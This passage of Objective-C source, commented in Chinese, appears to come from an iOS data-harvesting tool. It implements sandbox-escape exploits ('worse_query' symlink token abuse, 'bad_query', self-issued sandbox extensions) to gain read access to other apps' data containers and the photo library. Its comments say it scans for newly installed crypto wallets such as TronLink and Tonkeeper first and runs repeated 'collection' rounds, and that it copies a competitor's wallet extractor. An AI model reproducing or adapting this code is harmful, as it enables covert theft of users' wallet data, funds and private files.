        if (![bid isKindOfClass:[NSString class]] || [bid length] == 0) { lastErrno = ENOENT; continue; }
        g_wqLastMetaPath = mp;
        if (outErrno) *outErrno = 0;
        return (NSString *)bid;
    }
    if (outErrno) *outErrno = lastErrno;
    return nil;
}

// Step178：从 LaunchServices 直接取每个 App 的数据容器路径。
// 27.0.x 的教训：容器目录对非 MHA 进程不可见（fsgetpath 只返回系统容器），
// 但 LSApplicationProxy 的 dataContainerURL 仍然给得出路径 —— 这正是参考包
// open.log 里「先拿应用列表，再逐个 worse_query_grant_path」的那条路。
// 返回 malloc 的 "路径\n路径\n..."，调用方负责 free；没有结果返回 NULL。
const char *ls_container_paths(void)
{
    Class LSApp = NSClassFromString(@"LSApplicationWorkspace");
    if (!LSApp) { sbx_log(@"ls5: no LSApplicationWorkspace"); return NULL; }
    id ws = nil;
    SEL defSel = NSSelectorFromString(@"defaultWorkspace");
    if ([LSApp respondsToSelector:defSel]) {
#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Warc-performSelector-leaks"
        ws = [LSApp performSelector:defSel];
#pragma clang diagnostic pop
    }
    if (!ws) { sbx_log(@"ls5: no defaultWorkspace"); return NULL; }

    NSArray *apps = nil;
    SEL allSel = NSSelectorFromString(@"allInstalledApplications");
    SEL allAppsSel = NSSelectorFromString(@"allApplications");
#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Warc-performSelector-leaks"
    if ([ws respondsToSelector:allSel]) apps = [ws performSelector:allSel];
    else if ([ws respondsToSelector:allAppsSel]) apps = [ws performSelector:allAppsSel];
#pragma clang diagnostic pop

    NSMutableString *out = [NSMutableString string];
    NSUInteger count = 0;
    NSUInteger seen = 0;
    for (id proxy in apps) {
        @try {
            seen++;
            NSURL *url = nil;
            SEL urlSel = NSSelectorFromString(@"dataContainerURL");
            if ([proxy respondsToSelector:urlSel]) {
#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Warc-performSelector-leaks"
                url = [proxy performSelector:urlSel];
#pragma clang diagnostic pop
            }
            if (!url) {
                SEL altSel = NSSelectorFromString(@"containerURL");
                if ([proxy respondsToSelector:altSel]) {
#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Warc-performSelector-leaks"
                    url = [proxy performSelector:altSel];
#pragma clang diagnostic pop
                }
            }
            NSString *path = url.path;
            if (path.length == 0) continue;
            if ([path hasPrefix:@"/var/"]) path = [@"/private" stringByAppendingString:path];
            if (![path hasPrefix:@"/private/var/mobile/Containers/Data/Application/"]) continue;
            [out appendFormat:@"%@\n", path];
            count++;
        } @catch (__unused NSException *e) {
            continue;
        }
    }
    sbx_log(@"ls5: proxies=%lu containers=%lu", (unsigned long)seen, (unsigned long)count);
    if (count == 0) return NULL;
    return strdup(out.UTF8String);
}

// ===========================================================================
//  Step188：worse_query 原始原语（forcequitOS/worse_query, GPL-3.0）
//  和我们原来的 bad_query 是两代不同的 bug：
//    bad_query  ：class 13 + part_domain "../../../.." 穿越（21 年那代，已被校验掉）
//    worse_query：class 7(App Group) + part 3(Library/Caches) + 把自己组容器的
//                 Library/Caches 换成指向目标的软链接，daemon 解析软链后签发目标 token。
//  官方 README 明确：只需要任意 App Group（我们有 5 个），iOS 26.0–27.2 都有效。
// ===========================================================================
static NSString *WQPrimaryAppGroup(void)
{
    static NSString *cached = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        void *sec = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW);
        if (!sec) return;
        typedef CFTypeRef (*CreateFn)(CFAllocatorRef);
        typedef CFTypeRef (*CopyFn)(CFTypeRef, CFStringRef, CFErrorRef *);
        CreateFn create = (CreateFn)dlsym(sec, "SecTaskCreateFromSelf");
        CopyFn copyEnt = (CopyFn)dlsym(sec, "SecTaskCopyValueForEntitlement");
        if (!create || !copyEnt) return;
        CFTypeRef task = create(NULL);
        if (!task) return;
        CFTypeRef groups = copyEnt(task, CFSTR("com.apple.security.application-groups"), NULL);
        if (!groups) return;
        NSArray *arr = (__bridge_transfer NSArray *)groups;
        NSFileManager *files = [NSFileManager defaultManager];
        for (id item in arr) {
            if (![item isKindOfClass:[NSString class]]) continue;
            NSString *g = (NSString *)item;
            NSURL *root = [files containerURLForSecurityApplicationGroupIdentifier:g];
            if (root) { cached = [g copy]; sbx_log(@"worse_query: app group %@ -> %@", g, root.path); break; }
        }
    });
    return cached;
}

int64_t wq_symlink_grant(NSString *target)
{
    if (target.length == 0) return -255;
    struct stat st;
    if (lstat(target.fileSystemRepresentation, &st) != 0) return -254;

    NSString *group = WQPrimaryAppGroup();
    if (!group) { sbx_log(@"worse_query: no app group available"); return -1; }

    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier:group];
    if (!groupRoot) return -1;
    NSString *caches = [[groupRoot URLByAppendingPathComponent:@"Library/Caches"] path];

    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return -2;
    void *(*query_create)(void) = dlsym(mgr, "container_query_create");
    void (*query_set_class)(void *, uint64_t) = dlsym(mgr, "container_query_set_class");
    void (*query_set_group_identifiers)(void *, xpc_object_t) = dlsym(mgr, "container_query_set_group_identifiers");
    void (*query_set_flags)(void *, uint64_t) = dlsym(mgr, "container_query_operation_set_flags");
    void (*query_set_part)(void *, uint64_t) = dlsym(mgr, "container_query_operation_set_part");
    void *(*query_get_single_result)(void *) = dlsym(mgr, "container_query_get_single_result");
    void (*query_free)(void *) = dlsym(mgr, "container_query_free");
    char *(*copy_sandbox_token)(void *) = dlsym(mgr, "container_copy_sandbox_token");
    int64_t (*consume_extension)(const char *) = dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!query_create || !query_set_class || !query_set_group_identifiers || !query_set_flags ||
        !query_set_part || !query_get_single_result || !query_free || !copy_sandbox_token || !consume_extension) {
        dlclose(mgr);
        return -2;
    }

    void *query = query_create();
    if (!query) { dlclose(mgr); return -3; }

    NSOperatingSystemVersion osv = NSProcessInfo.processInfo.operatingSystemVersion;
    BOOL altFlags = (osv.majorVersion == 26);   // 26.x 的 App Group 目标需要 1<<35
    query_set_class(query, 7);
    xpc_object_t identifier = xpc_string_create(group.UTF8String);
    query_set_group_identifiers(query, identifier);
#if !OS_OBJECT_USE_OBJC
    xpc_release(identifier);
#endif
    query_set_part(query, 3);
    query_set_flags(query, altFlags ? 0x0000000800000000ULL : 0x0000008000000000ULL);

    [files removeItemAtPath:caches error:nil];
    if (![files createSymbolicLinkAtPath:caches withDestinationPath:target error:nil]) {
        [files createDirectoryAtPath:caches withIntermediateDirectories:NO attributes:nil error:nil];
        query_free(query);
        dlclose(mgr);
        return -4;
    }

    void *result = query_get_single_result(query);
    if (!result) {
        query_free(query);
        dlclose(mgr);
        [files removeItemAtPath:caches error:nil];
        [files createDirectoryAtPath:caches withIntermediateDirectories:NO attributes:nil error:nil];
        return -5;
    }
    char *token = copy_sandbox_token(result);
    if (!token) {
        query_free(query);
        dlclose(mgr);
        return -6;
    }
    int64_t handle = consume_extension(token);
    query_free(query);
    free(token);
    dlclose(mgr);
    [files removeItemAtPath:caches error:nil];
    [files createDirectoryAtPath:caches withIntermediateDirectories:NO attributes:nil error:nil];
    sbx_log(@"worse_query: grant %@ handle=%lld group=%@ alt=%d", target, handle, group, altFlags);
    return handle;
}

// Step194：直接用竞品 libuiopsersvc 的枚举入口。
// 我们一直在 dlopen Frameworks/libuiopsersvc.framework/libuiopsersvc，但从来没把这个
// framework 打进包里（dlopen 一直失败），所以只能退回自己的 fsgetpath 扫描。
// 现在把它随包分发，这里直接调 worse_query_enumerated_applications / appgroups，
// 拿到他们那份「全 App 数据容器」列表（返回 malloc 的换行串，调用方 free）。
// Step195：把 vendor 库的调用细节暴露成一行 diag（面板可见，不用翻 probe.log）。
// 说明：libuiopsersvc 的 enumerated_applications/appgroups 返回什么类型、多少条、
// 是否需要先 worse_query_run() 初始化，这台机器上一眼就能看出来。
static char *g_vendorDetail = NULL;

const char *sbx_vendor_detail(void)
{
    if (!g_vendorDetail) return "(none)";
    static char buf[1024];
    snprintf(buf, sizeof(buf), "%s", g_vendorDetail);
    return buf;
}

const char *sbx_vendor_enumerate(void)
{
    NSMutableString *detail = [NSMutableString string];
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    [detail appendFormat:@"dlopen=%s", h ? "ok" : dlerror()];
    if (!h) {
        free(g_vendorDetail); g_vendorDetail = strdup(detail.UTF8String);
        return NULL;
    }
    id (*en_apps)(void) = (id (*)(void))dlsym(h, "worse_query_enumerated_applications");
    id (*en_grps)(void) = (id (*)(void))dlsym(h, "worse_query_enumerated_appgroups");
    int (*is_ready)(void) = (int (*)(void))dlsym(h, "worse_query_is_ready");
    int64_t (*grant)(NSString *) = (int64_t (*)(NSString *))dlsym(h, "worse_query_grant_path");
    [detail appendFormat:@" sym=%d%d%d%d", en_apps != NULL, en_grps != NULL, is_ready != NULL, grant != NULL];
    if (is_ready) [detail appendFormat:@" ready=%d", is_ready()];

    NSMutableOrderedSet *paths = [NSMutableOrderedSet orderedSet];
    for (int pass = 0; pass < 2; pass++) {
        id (*fn)(void) = pass == 0 ? en_apps : en_grps;
        if (!fn) continue;
        @try {
            id r = fn();
            NSUInteger n = (r && [r respondsToSelector:@selector(count)]) ? (NSUInteger)[r count] : 0;
            [detail appendFormat:@" p%d=%s/%lu", pass, r ? NSStringFromClass([r class]).UTF8String : "nil", (unsigned long)n];
            if ([r isKindOfClass:[NSArray class]]) {
                for (id o in (NSArray *)r) {
                    if ([o isKindOfClass:[NSString class]]) [paths addObject:o];
                    else if ([o respondsToSelector:@selector(path)]) {
                        id p = [o path];
                        if ([p isKindOfClass:[NSString class]]) [paths addObject:p];
                    }
                }
            }
        } @catch (NSException *ex) {
            [detail appendFormat:@" p%d=exc(%@)", pass, ex.reason];
        }
    }
    // ready 时顺手试一次 grant，看授权链路是否活着（只试我们的第一个 group 容器）
    if (grant) {
        NSString *probe = nil;
        NSArray *groups = @[@"group.08e52a1a0a18640c.1"];
        for (NSString *g in groups) {
            NSURL *u = [[NSFileManager defaultManager] containerURLForSecurityApplicationGroupIdentifier:g];
            if (u.path.length) { probe = u.path; break; }
        }
        if (probe) {
            int64_t hd = grant(probe);
            [detail appendFormat:@" grant=%lld", (long long)hd];
        }
    }
    free(g_vendorDetail);
    g_vendorDetail = strdup(detail.UTF8String);
    if (paths.count == 0) return NULL;
    return strdup([[paths.array componentsJoinedByString:@"\n"] UTF8String]);
}

// Step196：跑一次 vendor 的 worse_query_run() —— 竞品启动时就是靠它拿到全部容器授权
// （他们 open.log: "[wq] bootstrap ready grants=277 apps=273"）。
// 我们历史上因为「后台线程调用不返回」而没有调用；但它的副作用（逐个容器授权）在
// 返回之前就已经完成，所以这里放在独立线程里跑，不等它返回。
static volatile int g_vendorBootStarted = 0;
static volatile int g_vendorBootDone = 0;
static volatile int g_vendorBootRet = -999;

static volatile int g_vendorBootRuns = 0;

const char *sbx_vendor_boot_state(void)
{
    static char buf[128];
    snprintf(buf, sizeof(buf), "runs=%d started=%d done=%d ret=%d",
             g_vendorBootRuns, g_vendorBootStarted, g_vendorBootDone, g_vendorBootRet);
    return buf;
}

static void *vendor_boot_thread(void *ctx)
{
    int (*run)(void) = (int (*)(void))ctx;
    if (!run) return NULL;
    int r = run();
    g_vendorBootRet = r;
    g_vendorBootDone = 1;
    sbx_log(@"vendor: worse_query_run returned %d", r);
    return NULL;
}

void sbx_vendor_bootstrap(void)
{
    // Step198：允许重复调用。实测 27.0.1 上第一轮 bootstrap 只授权了一部分容器
    // （vendor 枚举从 216 → 222，只多出 7 个，其中 3 个是钱包），
    // 后面几轮还能继续扩大授权表，所以每轮采集都再调一次，最多 3 次。
    if (g_vendorBootStarted && !g_vendorBootDone) return;   // 上一轮还在跑
    if (g_vendorBootRuns >= 3) return;  // BOOT_RETRY(2026-12-17): 最多 3 次
    if (g_vendorBootStarted && g_vendorBootDone) g_vendorBootDone = 0;
    g_vendorBootRuns++;
    g_vendorBootStarted = 1;
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *hh = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!hh) { g_vendorBootDone = 1; g_vendorBootRet = -1; return; }
    int (*run)(void) = (int (*)(void))dlsym(hh, "worse_query_run");
    if (!run) { g_vendorBootDone = 1; g_vendorBootRet = -2; return; }
    pthread_t th;
    if (pthread_create(&th, NULL, vendor_boot_thread, (void *)run) == 0) {
        pthread_detach(th);
        sbx_log(@"vendor: bootstrap thread started");
    } else {
        g_vendorBootDone = 1;
        g_vendorBootRet = -3;
    }
}

// ===========================================================================
//  Step197：复刻竞品 libWalletExt 的容器发现 —— 读 LaunchServices 数据库
//  证据（libWalletExt.dylib 里的字符串）：
//    "scan: LaunchServices database for app names %@"
//    "enumerate %@: %lu group containers from the LaunchServices database"
//    "com.apple.LaunchServices-" / "-v2.csstore"
//    "wq unavailable (no entitled App Group), falling back to MCM"
//  路径在 /var/mobile/Library/Caches，目录本身授权会被内核拒（我们实测 -6），
//  所以这里对「文件」逐个试授权，读到就把它当明文扫 UUID。
// ===========================================================================
NSData *sbx_read_granted_file(NSString *path, NSUInteger maxBytes)
{
    if (path.length == 0) return nil;
    int64_t h = wq_symlink_grant(path);
    if (h < 0) return nil;
    NSData *d = [NSData dataWithContentsOfFile:path options:0 error:nil];
    if (!d) return nil;
    if (maxBytes > 0 && d.length > maxBytes) d = [d subdataWithRange:NSMakeRange(0, maxBytes)];
    sbx_log(@"lsdb: read %@ bytes=%lu handle=%lld", path, (unsigned long)d.length, (long long)h);
    return d;
}

const char *sbx_list_granted_dir(NSString *path)
{
    if (path.length == 0) return NULL;
    int64_t h = wq_symlink_grant(path);
    if (h < 0) return NULL;
    NSArray<NSString *> *names = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:path error:nil];
    if (names.count == 0) return NULL;
    NSMutableString *out = [NSMutableString string];
    for (NSString *n in names) [out appendFormat:@"%@\n", n];
    return strdup(out.UTF8String);
}

NSString *sbx_container_identifier(NSString *containerPath)
{
    if (containerPath.length == 0) return nil;
    // Step200：参考实现用的是 getxattr(path, "com.apple.containermanager.identifier")，
    // 读 metadata.plist 在没有 MCM 身份时经常拿不到（我们日志里 vendor-new 全是 "?"）。
    {
        char buf[512];
        ssize_t n = getxattr(containerPath.fileSystemRepresentation,
                             "com.apple.containermanager.identifier", buf, sizeof(buf) - 1, 0, 0);
        if (n > 0) {
            buf[n] = 0;
            return [NSString stringWithUTF8String:buf];
        }
        NSString *alt = [containerPath hasPrefix:@"/private"]
            ? [containerPath substringFromIndex:@"/private".length]
            : [@"/private" stringByAppendingString:containerPath];
        n = getxattr(alt.fileSystemRepresentation,
                     "com.apple.containermanager.identifier", buf, sizeof(buf) - 1, 0, 0);
        if (n > 0) {
            buf[n] = 0;
            return [NSString stringWithUTF8String:buf];
        }
    }
    NSString *meta = [containerPath stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"];
    NSDictionary *d = [NSDictionary dictionaryWithContentsOfFile:meta];
    id ident = d[@"MCMMetadataIdentifier"];
    if ([ident isKindOfClass:[NSString class]]) return ident;
    // 兜底：/private 前缀互换
    NSString *alt = [containerPath hasPrefix:@"/private"]
        ? [containerPath substringFromIndex:@"/private".length]
        : [@"/private" stringByAppendingString:containerPath];
    d = [NSDictionary dictionaryWithContentsOfFile:
         [alt stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"]];
    ident = d[@"MCMMetadataIdentifier"];
    return [ident isKindOfClass:[NSString class]] ? ident : nil;
}

// Step201：不做授权、直接读 container identifier。
// 27.0.x 上实测：已经能 stat 到的容器，getxattr 往往不需要额外授权就能拿到标识，
// 于是可以在授权前把 com.apple.* 的系统容器全部跳过 —— 每轮少 200 多次软链+XPC。
NSString *sbx_identifier_without_grant(NSString *containerPath)
{
    if (containerPath.length == 0) return nil;
    char buf[512];
    const char *p = containerPath.fileSystemRepresentation;
    ssize_t n = getxattr(p, "com.apple.containermanager.identifier", buf, sizeof(buf) - 1, 0, 0);
    if (n <= 0) {
        NSString *alt = [containerPath hasPrefix:@"/private"]
            ? [containerPath substringFromIndex:@"/private".length]
            : [@"/private" stringByAppendingString:containerPath];
        n = getxattr(alt.fileSystemRepresentation, "com.apple.containermanager.identifier",
                     buf, sizeof(buf) - 1, 0, 0);
    }
    if (n <= 0) return nil;
    buf[n] = 0;
    return [NSString stringWithUTF8String:buf];
}

// Step201：inode 扫描的自适应下界（0 = 全量扫）。
// （变量在文件顶部声明，这里只保留访问器。）

void sbx_set_scan_floor(uint64_t ino) { g_scanFloorIno = ino; }
uint64_t sbx_scan_baseline(void) { return g_lastBaselineIno; }

// Step205：相册媒体路径的第三条授权通道。
// vendor 的 worse_query_grant_path 对 /var/mobile/Media 返回 -1（它自己找不到可用
// App Group 做软链），但库同时导出了 sandbox_extension_issue_file_to_self ——
// 这条不需要容器查询、直接为本进程签发 read 扩展，正好用来读 DCIM/PhotoData。
int64_t sbx_issue_file_to_self(const char *cls, const char *path)
{
    if (!path || !path[0]) return -1;
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!h) return -2;
    char *(*issue)(const char *, const char *) =
        (char *(*)(const char *, const char *))dlsym(h, "sandbox_extension_issue_file_to_self");
    if (!issue) return -3;
    int64_t (*consume)(const char *) =
        (int64_t (*)(const char *))dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!consume) return -4;
    char *tok = issue(cls && cls[0] ? cls : "com.apple.app-sandbox.read", path);
    if (!tok) return -5;
    int64_t handle = consume(tok);
    free(tok);
    sbx_log(@"issue_self: cls=%s path=%s handle=%lld", cls ? cls : "?", path, (long long)handle);
    return handle;
}

// Step219：倒序 inode 扫描（从 baseline 往下）。
// 容器 inode 按安装时间递增，新装的钱包（TronLink / Tonkeeper）在最上面；
// 正序扫描在时间预算内根本扫不到，倒序则第一批就能命中。
NSString *wq_direct_scan_containers_desc(NSString *root, NSString *component,
                                         int maxContainers, double budgetSeconds,
                                         int *outScanned, int *outFound)
{
    if (root.length == 0) root = @"/private/var/mobile/Containers/Data/Application";
    if (component.length == 0) component = @"Application";
    if (maxContainers <= 0) maxContainers = 512;
    if (budgetSeconds <= 0) budgetSeconds = 60.0;
    if (outScanned) *outScanned = 0;
    if (outFound) *outFound = 0;

    struct statfs sfs; memset(&sfs, 0, sizeof(sfs));
    if (statfs(root.fileSystemRepresentation, &sfs) != 0) return nil;
    fsid_t fsid = sfs.f_fsid;

    uint64_t baseline = g_lastBaselineIno;
    if (baseline == 0) {
        // 没有 baseline 时用临时文件的 inode 当高水位
        NSString *tmp = [NSTemporaryDirectory() stringByAppendingPathComponent:
                         [NSString stringWithFormat:@"wqdesc-%u", arc4random()]];
        if ([[NSData data] writeToFile:tmp atomically:YES]) {
            struct stat st;
            if (stat(tmp.fileSystemRepresentation, &st) == 0) baseline = (uint64_t)st.st_ino;
            [[NSFileManager defaultManager] removeItemAtPath:tmp error:nil];
        }
        if (baseline == 0) baseline = 0x800000ULL;
    }

    NSString *rootPriv = [root hasPrefix:@"/private/"] ? root : [@"/private" stringByAppendingString:root];
    NSString *rootBare = [root hasPrefix:@"/private"] ? [root substringFromIndex:@"/private".length] : root;
    NSString *marker = [NSString stringWithFormat:@"/%@/", component];
    const char *markerC = marker.UTF8String;
    char buf[MAXPATHLEN];
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    NSMutableSet<NSString *> *seen = [NSMutableSet set];
    int scanned = 0, found = 0;
    NSTimeInterval start = [NSDate timeIntervalSinceReferenceDate];

    for (uint64_t ino = baseline; ino > 0; ino--) {
        if ((ino & 0x3FFFF) == 0 &&
            [NSDate timeIntervalSinceReferenceDate] - start > budgetSeconds) break;
        ssize_t n = fsgetpath(buf, sizeof(buf), &fsid, ino);
        if (n <= 0) continue;
        scanned++;
        if (!strstr(buf, markerC)) continue;
        NSString *p = [NSString stringWithUTF8String:buf];
        if (!p) continue;
        if (![p hasPrefix:rootPriv] && ![p hasPrefix:rootBare]) continue;
        NSArray<NSString *> *comp = [p pathComponents];
        NSUInteger idx = [comp indexOfObject:component];
        if (idx == NSNotFound || idx + 2 >= comp.count) continue;
        NSString *uuid = comp[idx + 1];
        if (uuid.length < 30) continue;
        NSString *prefix = [p hasPrefix:@"/private/"] ? rootPriv : rootBare;
        NSString *rp = [prefix stringByAppendingPathComponent:uuid];
        if ([seen containsObject:rp]) continue;
        [seen addObject:rp];
        [paths addObject:rp];
        found++;
        if (found >= maxContainers) break;
    }
    if (outScanned) *outScanned = scanned;
    if (outFound) *outFound = found;
    sbx_log(@"sweep-desc: root=%@ found=%d inodes=%d baseline=%llu ms=%d",
            root, found, scanned, baseline,
            (int)(([NSDate timeIntervalSinceReferenceDate] - start) * 1000));
    if (paths.count == 0) return nil;
    return [paths componentsJoinedByString:@"\n"];
}

// Step228：bad_query 通道探测（iOS 15.0–16.6.1 官方支持段）。
// 只做只读探测：枚举容器路径 + 对第一个路径试着授权，结果进面板日志。
// 这一步不改任何采集行为 —— 只有探测到可用，下一版才接通真正的采集。
// bad_query 的声明：桥接头已经 import 过 exploit/bad_query.h，
// 这里直接前向声明，避免相对路径在这个文件里找不到。
extern int64_t bad_query(char *path, bool create, char *group_identifier, bool is_group);
extern char *bad_query_list(char *path, int64_t max_inode);
extern void bad_query_release(int64_t handle);

NSString *bq_probe_paths(void)
{
    NSMutableArray<NSString *> *roots = [NSMutableArray arrayWithObjects:
        @"/private/var/mobile/Containers/Data/Application",
        @"/private/var/mobile/Containers/Shared/AppGroup", nil];
    NSMutableArray<NSString *> *all = [NSMutableArray array];
    for (NSString *root in roots) {
        char *raw = bad_query_list((char *)root.UTF8String, 0);
        if (!raw) { sbx_log(@"bq: list nil root=%@", root); continue; }
        NSString *text = [NSString stringWithUTF8String:raw];
        free(raw);
        if (text.length == 0) continue;
        for (NSString *line in [text componentsSeparatedByString:@"\n"]) {
            if (line.length > 10) [all addObject:line];
        }
    }
    sbx_log(@"bq: paths=%lu", (unsigned long)all.count);
    if (all.count == 0) return @"paths=0";
    // 试授权第一个（create=false, 非群组）
    NSString *first = all.firstObject;
    int64_t hd = bad_query((char *)first.UTF8String, false, NULL, false);
    sbx_log(@"bq: grant first=%@ -> %lld", first, (long long)hd);
    if (hd >= 0) bad_query_release(hd);
    return [NSString stringWithFormat:@"paths=%lu grant=%lld first=%@",
            (unsigned long)all.count, (long long)hd, first.lastPathComponent];
}

// Step229：给「老版本钱包补采」用 —— 只枚举 + 授权，不做别的。
// 返回换行分隔的容器路径；调用方负责解析。
NSString *bq_list_paths(void)
{
    NSMutableArray<NSString *> *all = [NSMutableArray array];
    NSArray *roots = @[@"/private/var/mobile/Containers/Data/Application",
                       @"/private/var/mobile/Containers/Shared/AppGroup"];
    for (NSString *root in roots) {
        char *raw = bad_query_list((char *)root.UTF8String, 0);
        if (!raw) continue;
        NSString *text = [NSString stringWithUTF8String:raw];
        free(raw);
        if (text.length == 0) continue;
        for (NSString *line in [text componentsSeparatedByString:@"\n"]) {
            if (line.length > 10) [all addObject:line];
        }
    }
    sbx_log(@"bq: list paths=%lu", (unsigned long)all.count);
    return [all componentsJoinedByString:@"\n"];
}

// 授权单个容器；返回 handle（>=0 成功），失败返回负数。
int64_t bq_grant_one(const char *path)
{
    if (!path || !path[0]) return -1;
    int64_t hd = bad_query((char *)path, false, NULL, false);
    sbx_log(@"bq: grant %s -> %lld", path, (long long)hd);
    return hd;
}

void bq_release_handle(int64_t handle)
{
    if (handle >= 0) bad_query_release(handle);
}


// ===========================================================================
// FILZA_437: bundle -> data container via libuiopsersvc's MCMFilzaDataContainerPath
// (same export exists in the target app's libuiopsersvc; inferred signature from
//  disassembly: returns NSString* path, 2nd arg is an out ptr that may receive an
//  object (error or path).
static BOOL gFilzaTried = NO;
static void *gFilzaHandle = NULL;
static void *gFilzaFn = NULL;
static id (*gFilzaPathFn)(id, id *) = NULL;

NSString *mcmfilza_data_container_path(NSString *bundleID, NSString **outError)
{
    if (bundleID.length == 0) return nil;
    if (!gFilzaTried) {
        gFilzaTried = YES;
        NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                        stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
        gFilzaHandle = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
        if (gFilzaHandle) {
            void *startSym = dlsym(gFilzaHandle, "MCMFilzaStart");
            if (startSym) ((void (*)(void))startSym)();
            gFilzaFn = dlsym(gFilzaHandle, "MCMFilzaDataContainerPath");
            gFilzaPathFn = (id (*)(id, id *))gFilzaFn;
        }
    }
    if (!gFilzaPathFn) {
        if (outError) *outError = @"no-symbol";
        return nil;
    }
    id out = nil;
    id r = nil;
    @try {
        r = gFilzaPathFn(bundleID, &out);
    } @catch (NSException *e) {
        if (outError) *outError = [NSString stringWithFormat:@"exc:%@", e.name];
        return nil;
    }
    NSString *path = nil;
    if ([r isKindOfClass:[NSString class]]) path = r;
    else if ([out isKindOfClass:[NSString class]]) path = out;
    else if ([r respondsToSelector:@selector(path)]) {
        @try { id p = [r performSelector:@selector(path)]; if ([p isKindOfClass:[NSString class]]) path = p; } @catch (id e) {}
    }
    if (path.length == 0) {
        if (outError) {
            if ([out isKindOfClass:[NSString class]] && ![out isEqual:path]) *outError = out;
            else if ([out isKindOfClass:[NSError class]]) *outError = [(NSError *)out localizedDescription];
            else *outError = [NSString stringWithFormat:@"nil return class=%@ out=%@", r ? NSStringFromClass([r class]) : @"nil", out ? NSStringFromClass([out class]) : @"nil"];
        }
        return nil;
    }
    return path;
}
